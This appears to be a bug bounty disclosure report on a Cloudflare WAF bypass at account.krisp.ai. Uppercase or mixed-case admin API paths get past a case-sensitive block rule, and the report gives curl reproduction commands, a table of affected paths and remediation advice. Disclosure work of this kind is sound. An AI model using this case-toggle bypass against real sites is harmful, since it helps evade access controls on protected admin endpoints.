# Cloudflare WAF Bypass via Case-Toggle on Admin API Paths — account.krisp.ai

## Summary

The Krisp account portal at `account.krisp.ai` uses a Cloudflare WAF rule to block access to admin API paths. The rule matches lowercase paths (e.g., `/api/admin`) and returns 403 "nice try." However, the backend routes requests case-insensitively, so uppercase variants like `/API/ADMIN` bypass the WAF rule entirely and reach the application server, which returns HTTP 200. Multiple admin-related paths are affected.

## Severity

**Medium** — WAF bypass on explicitly protected admin paths. While the SPA behind these paths currently requires authentication, the bypass defeats a deliberate security control and could be escalated if server-side admin endpoints exist at these paths.

## Affected Asset

`https://account.krisp.ai`

---

## Steps to Reproduce

### 1. Confirm WAF blocks lowercase admin path

```bash
curl -sk "https://account.krisp.ai/api/admin"
```

**Response:** HTTP 403
```
nice try.
```

### 2. Bypass with uppercase

```bash
curl -sk -o /dev/null -w "%{http_code}" "https://account.krisp.ai/API/ADMIN"
```

**Response:** HTTP 200 (1745 bytes of HTML content)

### 3. Multiple paths affected

| Path | Lowercase (blocked) | Uppercase (bypassed) |
|------|---------------------|---------------------|
| `/api/admin` | 403 | 200 |
| `/api/admin/users` | 403 | 200 |
| `/api/admin/settings` | 403 | 200 |
| `/api/admin/dashboard` | 403 | 200 |
| `/api/v1/admin` | 403 | 200 |

### 4. Mixed case also works

```bash
curl -sk -o /dev/null -w "%{http_code}" "https://account.krisp.ai/Api/Admin"
```

**Response:** 200

## Impact

- **WAF rule bypass**: The explicit "nice try." response proves this path is intentionally protected. The case-toggle trivially bypasses this protection.
- **Escalation risk**: If any server-side API endpoints exist at these paths (as opposed to the SPA catch-all), the bypass exposes them without the intended WAF protection.
- **Defense-in-depth failure**: The WAF rule provides a false sense of security while being trivially bypassable.

## Root Cause

The Cloudflare WAF rule uses case-sensitive pattern matching (matching only lowercase `/api/admin`), but the origin server routes requests case-insensitively. This mismatch allows uppercase or mixed-case paths to bypass the WAF while still reaching the intended backend handler.

## Suggested Remediation

1. **Update the WAF rule** to use case-insensitive matching (Cloudflare supports `lower()` transform in WAF expressions)
2. **Normalize request paths** to lowercase at the edge before WAF evaluation
3. **Implement server-side access control** as defense-in-depth rather than relying solely on WAF rules
